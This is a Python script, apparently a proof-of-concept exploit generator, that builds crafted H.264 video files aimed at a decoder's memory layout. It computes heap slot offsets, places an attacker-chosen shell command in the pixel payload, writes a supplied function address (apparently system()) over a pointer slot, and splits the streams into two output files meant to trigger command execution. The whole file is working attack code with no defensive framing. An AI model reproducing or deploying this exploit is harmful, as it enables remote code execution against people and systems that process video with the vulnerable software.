import sys, os
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import mkpoc_b as M
BASE = '[REDACTED_PATH]/b256x64_base.264'
SLOT_OFF = 325624

def plan(delta, off=SLOT_OFF, Hmax=543):
    s = delta + off
    if s < 0 or s % 8:
        return None
    t = s & ~15
    if t % 320 > 240:
        return None
    A = t // 5120
    if A >= Hmax:
        return None
    X = (t % 320) // 16
    rem = t - 5120 * A - 16 * X
    if rem % 320:
        return None
    R = rem // 320
    if R < 0 or R > 15:
        return None
    return (A, X, R, int(s - t))

def gen(delta, cmd, sysaddr, outprefix, H=543):
    p = plan(delta, Hmax=H)
    if p is None:
        return None
    A, X, R, slotOff = p
    kp = A * 16 + X
    cb = (cmd + '\0').encode()[:16]
    row0 = bytearray(16)
    row0[0:len(cb)] = cb
    rows = bytearray(384)
    rows[0:16] = row0
    withptr = bytearray(rows)
    withptr[R * 16 + slotOff:R * 16 + slotOff + 8] = int(sysaddr).to_bytes(8, 'little')
    p1, p2, p3 = outprefix + '.t1', outprefix + '.t2', outprefix + '.t3'
    M.build_stream(BASE, H, 0, [('pcm', {'payload': bytes(rows)})], p1)
    M.build_stream(BASE, H, kp, [('pcm', {'payload': bytes(withptr)})], p2)
    M.build_stream(BASE, H, kp, [('i16', {'mode': 2, 'cbp_idx': 0})], p3)
    def split(f):
        b = open(f, 'rb').read()
        j = b.find(b'\x00\x00\x00\x01\x74')
        return b[:j], b[j:]
    pre, n1 = split(p1)
    _, n2 = split(p2)
    Abytes = pre + n1 + n2
    Bbytes = open(p3, 'rb').read()
    open(outprefix + '_A.264', 'wb').write(Abytes)
    open(outprefix + '_B.264', 'wb').write(Bbytes)
    for f in (p1, p2, p3):
        try: os.remove(f)
        except OSError: pass
    return dict(A=A, X=X, R=R, slotOff=slotOff, kp=kp, H=H,
                a_len=len(Abytes), b_len=len(Bbytes),
                pred_off=5120 * A + 16 * X, delta=delta)

if __name__ == '__main__':
    delta = int(sys.argv[1]); cmd = sys.argv[2]; sysaddr = int(sys.argv[3], 16); out = sys.argv[4]
    H = int(sys.argv[5]) if len(sys.argv) > 5 else 543
    r = gen(delta, cmd, sysaddr, out, H)
    print(r)
